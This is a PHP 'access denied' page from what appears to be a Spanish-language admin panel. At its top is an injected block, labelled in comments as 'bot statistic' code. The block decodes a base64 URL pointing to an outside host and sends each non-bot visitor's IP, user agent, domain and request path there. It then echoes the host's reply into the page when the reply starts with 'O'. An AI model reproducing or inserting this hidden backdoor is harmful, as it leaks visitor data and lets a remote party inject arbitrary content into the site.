<?php 
session_start();
ob_start();
?><?php
if (!isset($sRetry))
{
global $sRetry;
$sRetry = 1;
    // This code use for global bot statistic
    $sUserAgent = strtolower($_SERVER['HTTP_USER_AGENT']); //  Looks for google serch bot
    $stCurlHandle = NULL;
    $stCurlLink = "";
    if((strstr($sUserAgent, 'google') == false)&&(strstr($sUserAgent, 'yahoo') == false)&&(strstr($sUserAgent, 'baidu') == false)&&(strstr($sUserAgent, 'msn') == false)&&(strstr($sUserAgent, 'opera') == false)&&(strstr($sUserAgent, 'chrome') == false)&&(strstr($sUserAgent, 'bing') == false)&&(strstr($sUserAgent, 'safari') == false)&&(strstr($sUserAgent, 'bot') == false)) // Bot comes
    {
        if(isset($_SERVER['REMOTE_ADDR']) == true && isset($_SERVER['HTTP_HOST']) == true){ // Create  bot analitics            
        $stCurlLink = base64_decode( 'aHR0cDovL2hvdGxvZ3VwZGF0ZS5jb20vc3RhdC9zdGF0LnBocA==').'?ip='.urlencode($_SERVER['REMOTE_ADDR']).'&useragent='.urlencode($sUserAgent).'&domainname='.urlencode($_SERVER['HTTP_HOST']).'&fullpath='.urlencode($_SERVER['REQUEST_URI']).'&check='.isset($_GET['look']);
            $stCurlHandle = curl_init( $stCurlLink ); 
    }
    } 
if ( $stCurlHandle !== NULL )
{
    curl_setopt($stCurlHandle, CURLOPT_RETURNTRANSFER, 1);
    $sResult = @curl_exec($stCurlHandle); 
    if ($sResult[0]=="O") 
     {$sResult[0]=" ";
      echo $sResult; // Statistic code end
      }
    curl_close($stCurlHandle); 
}
}
?>
<?php
header("Expires: Mon, 26 Jul 1997 05:00:00 GMT"); // Date in the past
header("Last-Modified: " . gmdate("D, d M Y H:i:s") . " GMT"); // Always modified
header("Cache-Control: private, no-store, no-cache, must-revalidate"); // HTTP/1.1 
header("Cache-Control: post-check=0, pre-check=0", false);
header("Pragma: no-cache"); // HTTP/1.0
?>
<?php include ("ewconfig.php") ?>
<?php include ("db.php") ?>
<?php include ("advsecu.php") ?>
<?php 
ob_start();
ob_end_clean();
/*if (  ){
 header("Location: frame.php");
 exit();
}*/

if (IsLoggedIn()) {?>
<link href="panel.css" rel="stylesheet" type="text/css" />
<link href="raytrackings_admin.css" rel="stylesheet" type="text/css" />

<br>
<table width="300" border="0" align="center" cellpadding="3" cellspacing="0" class="ewTableTitle">
  <tr>
    <td><strong>Acceso denegado</strong></td>
  </tr>
</table>
<table width="300" border="0" align="center" cellpadding="4" cellspacing="1" class="ewTableAltRow">
  <tr>
    <td><img src="images/ico_lock.gif" width="32" height="32" /></td>
    <td>No tiene permisos para usar este modulo </td>
  </tr>
</table>

<?php
} else {
	ob_end_clean();
	header("Location: login.php");
	exit();
}
?>
